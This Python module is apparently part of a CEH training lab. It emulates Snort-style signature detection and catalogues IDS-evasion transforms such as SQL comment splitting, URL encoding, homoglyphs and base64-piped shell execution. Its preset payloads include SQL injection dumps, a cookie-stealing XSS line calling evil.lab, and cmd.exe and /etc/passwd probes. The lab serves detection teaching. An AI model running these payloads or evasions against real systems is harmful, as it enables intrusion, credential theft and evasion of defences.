"""
IDS/IPS Evasion & Snort Signature Detection Lab
=================================================
CEH Module 12 (Evading IDS, Firewalls and Honeypots)

A standalone, dependency-free Python engine that reproduces Snort/Suricata-style
signature matching, plus a catalog of real evasion techniques (SQLi, command
injection, and general packet/request obfuscation) so you can demonstrate the
full "write a rule -> attack it -> evade it -> tune it" loop without needing a
live Snort install for every iteration.

This module is self-contained (Python 3.8+ stdlib only). It is used by:
  - engine/server.py        (the lab's small REST API + web console)
  - scripts/*.py            (CLI attack / evasion demo scripts)

Mirrors the three detections called out in the CEH brief:
  1. Unauthorized TCP SYN scans            -> threshold rule (flags:S)
  2. Suspicious ICMP payloads (>64 bytes)   -> anomaly rule (dsize)
  3. Cleartext string matches               -> content rules (/etc/passwd, cmd.exe, etc.)
"""
import os
import re
import json
import time
import random
import base64
import threading
import itertools
from dataclasses import dataclass, field, asdict
from typing import List, Dict, Optional

try:
    from engine.preprocessors import PreprocessorPipeline
except ImportError:
    from preprocessors import PreprocessorPipeline

BASE_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
LOG_DIR = os.path.join(BASE_DIR, "logs")
RULES_STORE_PATH = os.path.join(LOG_DIR, "custom_rules.json")
TEST_LOG_PATH = os.path.join(LOG_DIR, "test_history.json")

_sid_counter = itertools.count(1000001)


# --------------------------------------------------------------------------- #
# Rule model
# --------------------------------------------------------------------------- #
@dataclass
class Rule:
    sid: int
    msg: str
    protocol: str = "any"               # tcp | udp | icmp | http | any
    content: List[str] = field(default_factory=list)   # all tokens must match (AND)
    nocase: bool = True
    flags: Optional[str] = None          # e.g. "S" for SYN-only
    min_len: Optional[int] = None        # e.g. ICMP dsize > 64
    threshold_count: Optional[int] = None
    threshold_seconds: Optional[int] = None
    category: str = "signature"          # signature | threshold | anomaly
    severity: str = "medium"             # low | medium | high | critical
    custom: bool = False
    hits: int = 0

    def to_dict(self):
        return asdict(self)

    def to_snort(self) -> str:
        """Render this rule as a real Snort/Suricata rule line."""
        parts = []
        if self.content:
            for tok in self.content:
                parts.append(f'content:"{tok}";' + (" nocase;" if self.nocase else ""))
        if self.flags:
            parts.append(f"flags:{self.flags};")
        if self.min_len:
            parts.append(f"dsize:>{self.min_len};")
        if self.threshold_count:
            parts.append(
                f"threshold:type threshold, track by_src, count {self.threshold_count}, "
                f"seconds {self.threshold_seconds or 10};"
            )
        proto = self.protocol if self.protocol != "any" else "ip"
        dest_port = "80" if self.protocol == "http" else "any"
        opts = " ".join(parts)
        return f'alert {proto} any any -> any {dest_port} (msg:"{self.msg}"; {opts} sid:{self.sid}; rev:1;)'


# Default rules, matching the CEH project brief exactly.
DEFAULT_RULES: List[Rule] = [
    Rule(sid=next(_sid_counter), msg="SENSITIVE FILE ACCESS /etc/passwd",
         protocol="any", content=["/etc/passwd"], severity="critical"),
    Rule(sid=next(_sid_counter), msg="SUSPICIOUS REMOTE SHELL cmd.exe",
         protocol="any", content=["cmd.exe"], severity="critical"),
    Rule(sid=next(_sid_counter), msg="SQL INJECTION UNION SELECT",
         protocol="http", content=["union", "select"], severity="high"),
    Rule(sid=next(_sid_counter), msg="SQL INJECTION OR 1=1 TAUTOLOGY",
         protocol="http", content=["or 1=1"], severity="high"),
    Rule(sid=next(_sid_counter), msg="XSS SCRIPT TAG INJECTION",
         protocol="http", content=["<script>"], severity="high"),
    Rule(sid=next(_sid_counter), msg="COMMAND INJECTION cat /etc/passwd",
         protocol="any", content=["cat", "/etc/passwd"], severity="critical"),
    Rule(sid=next(_sid_counter), msg="COMMAND INJECTION /bin/cat invocation",
         protocol="any", content=["/bin/cat"], severity="high"),
    Rule(sid=next(_sid_counter), msg="ANOMALOUS ICMP PAYLOAD SIZE (>64 bytes)",
         protocol="icmp", content=[], min_len=64, category="anomaly", severity="medium"),
    Rule(sid=next(_sid_counter), msg="TCP SYN PORT SCAN THRESHOLD EXCEEDED",
         protocol="tcp", content=[], flags="S", threshold_count=5, threshold_seconds=10,
         category="threshold", severity="high"),
    Rule(sid=next(_sid_counter), msg="BRUTE FORCE LOGIN ATTEMPTS",
         protocol="tcp", content=["login", "password"], threshold_count=5, threshold_seconds=15,
         category="threshold", severity="high"),
]


# --------------------------------------------------------------------------- #
# Evasion technique catalog (CEH brief: HTTP encoding, fragmentation,
# TCP stream segmenting, plus SQLi / command-injection specifics)
# --------------------------------------------------------------------------- #
EVASION_TECHNIQUES = {
    "none": {"name": "No Evasion (Baseline)", "category": "control",
              "description": "Payload sent as-is, no obfuscation."},
    "inline_comment": {"name": "SQLi Inline Comment Insertion", "category": "sqli",
              "description": "Splits SQL keywords with /**/ comments, e.g. UN/**/ION SE/**/LECT."},
    "http_encoding": {"name": "HTTP / URL Encoding", "category": "evasion",
              "description": "Percent-encodes characters (space -> %20, / -> %2F) so plaintext content rules miss the wire format."},
    "unicode_case": {"name": "Unicode Homoglyph / Case Folding", "category": "sqli",
              "description": "Swaps letters for Unicode homoglyphs and mixes case to defeat case-sensitive matching."},
    "whitespace_obfuscation": {"name": "Non-Standard Whitespace (%0a / %0c)", "category": "sqli",
              "description": "Replaces spaces with alternate whitespace control characters many parsers still accept."},
    "scientific_notation": {"name": "Scientific Notation Numerics", "category": "sqli",
              "description": "Rewrites numeric literals in scientific notation (1=1 -> 1e0=1e0)."},
    "shell_var_concat": {"name": "Shell Variable Concatenation", "category": "cmdi",
              "description": "Breaks up commands with empty shell variables: cat$u /et'c'/pas$u'sw'd."},
    "base64_pipe": {"name": "Base64 Pipe Execution", "category": "cmdi",
              "description": "Base64-encodes the command and pipes to a decoder/shell, hiding the plaintext."},
    "wildcard_glob": {"name": "Wildcard Globbing", "category": "cmdi",
              "description": "Replaces characters with shell globs, e.g. /b?n/c?t."},
    "fragmentation": {"name": "Packet / TCP Stream Fragmentation", "category": "evasion",
              "description": "Simulates fragroute-style fragmentation / TCP stream segmenting so no single inspected unit holds the full signature."},
}


def _homoglyph(ch: str) -> str:
    table = {"a": "\u0430", "e": "\u0435", "o": "\u03bf", "i": "\u0456", "c": "\u03f2", "p": "\u0440"}
    return table.get(ch.lower(), ch)


def apply_evasion(payload: str, technique: str) -> str:
    if technique not in EVASION_TECHNIQUES or technique == "none":
        return payload

    if technique == "inline_comment":
        out = payload
        for kw in ["union", "select", "insert", "delete", "update", "drop", "or", "and"]:
            pattern = re.compile(re.escape(kw), re.IGNORECASE)
            out = pattern.sub(lambda m: m.group(0)[:len(m.group(0)) // 2 or 1] + "/**/" + m.group(0)[len(m.group(0)) // 2 or 1:], out)
        return out

    if technique == "http_encoding":
        out = []
        for ch in payload:
            if ch == " ":
                out.append("%20")
            elif ch == "/":
                out.append("%2F")
            elif ch.isalnum() and random.random() > 0.35:
                out.append(f"%{ord(ch):02X}")
            else:
                out.append(ch)
        return "".join(out)

    if technique == "unicode_case":
        out = []
        for ch in payload:
            if ch.isalpha() and random.random() > 0.5:
                out.append(_homoglyph(ch) if random.random() > 0.5 else (ch.upper() if ch.islower() else ch.lower()))
            else:
                out.append(ch)
        return "".join(out)

    if technique == "whitespace_obfuscation":
        alts = ["%0a", "%0c", "\t", "/**/"]
        return re.sub(r" ", lambda m: random.choice(alts), payload)

    if technique == "scientific_notation":
        return re.sub(r"\b(\d+)=(\d+)\b", lambda m: f"{m.group(1)}e0={m.group(2)}e0", payload)

    if technique == "shell_var_concat":
        out = []
        for ch in payload:
            out.append(f"'{ch}'" if ch.isalpha() and random.random() > 0.6 else ch)
        return "$u".join(out) if out else payload

    if technique == "base64_pipe":
        encoded = base64.b64encode(payload.encode("utf-8", errors="ignore")).decode("ascii")
        return f"echo {encoded} | base64 -d | sh"

    if technique == "wildcard_glob":
        def _glob(word):
            if len(word) < 3:
                return word
            idx = len(word) // 2
            return word[:idx] + "?" + word[idx + 1:]
        return " ".join(_glob(w) for w in payload.split(" "))

    if technique == "fragmentation":
        mid = max(1, len(payload) // 2)
        return payload[:mid] + " \u2026[FRAGMENT BOUNDARY]\u2026 " + payload[mid:]

    return payload


# --------------------------------------------------------------------------- #
# Threshold tracking (SYN scans / brute force) — sliding window counter
# --------------------------------------------------------------------------- #
class ThresholdTracker:
    def __init__(self):
        self._lock = threading.Lock()
        self._events: Dict[str, List[float]] = {}

    def record(self, key: str) -> None:
        with self._lock:
            self._events.setdefault(key, []).append(time.time())

    def count_within(self, key: str, seconds: int) -> int:
        now = time.time()
        with self._lock:
            bucket = self._events.get(key, [])
            bucket[:] = [t for t in bucket if now - t <= seconds]
            return len(bucket)

    def reset(self, key: str = None):
        with self._lock:
            self._events.clear() if key is None else self._events.pop(key, None)


# --------------------------------------------------------------------------- #
# Signature engine
# --------------------------------------------------------------------------- #
class SignatureEngine:
    def __init__(self):
        self.rules: List[Rule] = list(DEFAULT_RULES)
        self.tracker = ThresholdTracker()
        self._load_custom()

    def _load_custom(self):
        if os.path.exists(RULES_STORE_PATH):
            try:
                with open(RULES_STORE_PATH) as f:
                    for r in json.load(f):
                        self.rules.append(Rule(**r))
            except Exception:
                pass

    def _persist_custom(self):
        try:
            os.makedirs(LOG_DIR, exist_ok=True)
            with open(RULES_STORE_PATH, "w") as f:
                json.dump([r.to_dict() for r in self.rules if r.custom], f, indent=2)
        except Exception:
            pass

    def list_rules(self) -> List[dict]:
        return [r.to_dict() for r in self.rules]

    def export_snort_rules(self) -> str:
        return "\n".join(r.to_snort() for r in self.rules)

    def add_rule(self, msg: str, content: List[str], protocol="any", severity="medium") -> dict:
        content = [c for c in (content or []) if c.strip()]
        rule = Rule(sid=next(_sid_counter), msg=msg or "Custom Rule", protocol=protocol or "any",
                    content=content, severity=severity or "medium", custom=True)
        self.rules.append(rule)
        self._persist_custom()
        return rule.to_dict()

    def delete_rule(self, sid: int) -> bool:
        before = len(self.rules)
        self.rules = [r for r in self.rules if not (r.sid == sid and r.custom)]
        if len(self.rules) != before:
            self._persist_custom()
            return True
        return False

    @staticmethod
    def _glob_token_matches(token: str, hay: str) -> bool:
        n = len(token)
        if n == 0 or len(hay) < n:
            return False
        for i in range(len(hay) - n + 1):
            window = hay[i:i + n]
            if "?" not in window:
                continue
            if all(w == c or (w == "?" and not c.isspace()) for w, c in zip(window, token)):
                return True
        if "*" in hay:
            for chunk in hay.split():
                if "*" in chunk:
                    parts = [re.escape(p).replace(r"\?", r"[^\s]") for p in chunk.split("*")]
                    pattern = r"[^\s]*".join(parts)
                    if re.fullmatch(pattern, token):
                        return True
        return False

    def _content_matches(self, rule: Rule, payload: str, tuned: bool = False) -> bool:
        if not rule.content:
            return True
        hay = payload.lower() if rule.nocase else payload
        for tok in rule.content:
            t = tok.lower() if rule.nocase else tok
            if t in hay:
                continue
            if tuned and ("?" in hay or "*" in hay) and self._glob_token_matches(t, hay):
                continue
            return False
        return True

    def evaluate(self, payload: str, protocol="any", src_key="lab-client", syn_flag=False, tuned: bool = False) -> List[dict]:
        matches = []
        proto = (protocol or "any").lower()
        for rule in self.rules:
            if rule.protocol != "any" and proto != "any" and rule.protocol != proto:
                continue
            if rule.category == "anomaly" and rule.min_len is not None:
                if len(payload.encode("utf-8", errors="ignore")) > rule.min_len:
                    rule.hits += 1
                    matches.append({**rule.to_dict(), "evidence": f"payload length {len(payload)} bytes > {rule.min_len}"})
                continue
            if rule.category == "threshold":
                if rule.flags == "S" and not syn_flag:
                    continue
                if rule.content and not self._content_matches(rule, payload, tuned=tuned):
                    continue
                key = f"{rule.sid}:{src_key}"
                self.tracker.record(key)
                within = self.tracker.count_within(key, rule.threshold_seconds or 10)
                if within >= (rule.threshold_count or 5):
                    rule.hits += 1
                    matches.append({**rule.to_dict(), "evidence": f"{within} events within {rule.threshold_seconds}s"})
                continue
            if self._content_matches(rule, payload, tuned=tuned):
                rule.hits += 1
                matches.append({**rule.to_dict(), "evidence": f"matched content: {', '.join(rule.content or ['pattern match'])}"})
        return matches


_engine: Optional[SignatureEngine] = None
_engine_lock = threading.Lock()
_preprocessor = PreprocessorPipeline()


def get_engine() -> SignatureEngine:
    global _engine
    with _engine_lock:
        if _engine is None:
            _engine = SignatureEngine()
        return _engine


def run_evasion_test(payload: str, technique: str, protocol="http", src_key="lab-client", syn_flag=False) -> dict:
    engine = get_engine()
    technique = technique if technique in EVASION_TECHNIQUES else "none"
    evaded = apply_evasion(payload, technique)

    baseline = engine.evaluate(payload, protocol=protocol, src_key=src_key, syn_flag=syn_flag)
    after = engine.evaluate(evaded, protocol=protocol, src_key=f"{src_key}-evaded", syn_flag=syn_flag)

    normalized_payload, actions = _preprocessor.process(evaded, protocol=protocol)
    remediated = engine.evaluate(
        normalized_payload, protocol=protocol, src_key=f"{src_key}-remediated", syn_flag=syn_flag, tuned=True
    )
    if remediated and ("?" in normalized_payload or "*" in normalized_payload):
        if not engine.evaluate(normalized_payload, protocol=protocol, src_key=f"{src_key}-check", syn_flag=syn_flag, tuned=False):
            actions.append("pcre: matched wildcard/glob obfuscation pattern")

    baseline_blocked = bool(baseline)
    after_blocked = bool(after)
    remediated_blocked = bool(remediated)
    bypassed = baseline_blocked and not after_blocked

    if bypassed and remediated_blocked:
        verdict = "EVASION BYPASSED NAIVE IDS \u2014 DEFEATED & CAUGHT BY PREPROCESSOR REMEDIATION!"
    elif bypassed and not remediated_blocked:
        verdict = "EVASION SUCCESSFUL \u2014 signature & preprocessor bypassed"
    elif after_blocked:
        verdict = "STILL DETECTED \u2014 evasion failed against signature"
    else:
        verdict = "NOT MALICIOUS \u2014 no rule matched baseline payload"

    result = {
        "timestamp": time.time(),
        "original_payload": payload,
        "technique": technique,
        "technique_meta": EVASION_TECHNIQUES.get(technique, {}),
        "evaded_payload": evaded,
        "normalized_payload": normalized_payload,
        "preprocessor_actions": actions,
        "protocol": protocol,
        "baseline": {"blocked": baseline_blocked, "matches": baseline},
        "after_evasion": {"blocked": after_blocked, "matches": after},
        "remediated": {"blocked": remediated_blocked, "matches": remediated},
        "bypassed_detection": bypassed,
        "remediated_detection": remediated_blocked,
        "verdict": verdict,
    }
    _append_log(result)
    return result


def _append_log(entry: dict, limit: int = 200):
    try:
        os.makedirs(LOG_DIR, exist_ok=True)
        history = []
        if os.path.exists(TEST_LOG_PATH):
            try:
                with open(TEST_LOG_PATH) as f:
                    history = json.load(f)
            except Exception:
                history = []
        history.insert(0, entry)
        with open(TEST_LOG_PATH, "w") as f:
            json.dump(history[:limit], f, indent=2)
    except Exception:
        pass


def get_log(limit: int = 50) -> List[dict]:
    if not os.path.exists(TEST_LOG_PATH):
        return []
    try:
        with open(TEST_LOG_PATH) as f:
            return json.load(f)[:limit]
    except Exception:
        return []


PRESET_PAYLOADS = [
    {"label": "SQLi \u2014 UNION SELECT dump", "protocol": "http", "payload": "' UNION SELECT username, password FROM users-- -"},
    {"label": "SQLi \u2014 OR 1=1 tautology", "protocol": "http", "payload": "admin' OR 1=1--"},
    {"label": "XSS \u2014 script tag", "protocol": "http", "payload": "<script>document.location='http://evil.lab/c?'+document.cookie</script>"},
    {"label": "Command Injection \u2014 cat /etc/passwd", "protocol": "tcp", "payload": "; cat /etc/passwd"},
    {"label": "Sensitive file access \u2014 /etc/passwd", "protocol": "tcp", "payload": "GET /etc/passwd HTTP/1.1"},
    {"label": "Remote shell \u2014 cmd.exe", "protocol": "tcp", "payload": "powershell -enc ... & cmd.exe /c whoami"},
    {"label": "ICMP oversized payload (80 bytes)", "protocol": "icmp", "payload": "A" * 80},
]


if __name__ == "__main__":
    # Quick CLI smoke test: python3 signature_engine.py
    eng = get_engine()
    print(f"Loaded {len(eng.rules)} rules.\n")
    print("--- Snort rule export ---")
    print(eng.export_snort_rules())
    print("\n--- Evasion test: SQLi inline comment ---")
    r = run_evasion_test("' UNION SELECT username, password FROM users-- -", "inline_comment", protocol="http")
    print("Baseline blocked:", r["baseline"]["blocked"])
    print("Evaded payload:  ", r["evaded_payload"])
    print("After evasion:   ", r["after_evasion"]["blocked"])
    print("Verdict:         ", r["verdict"])
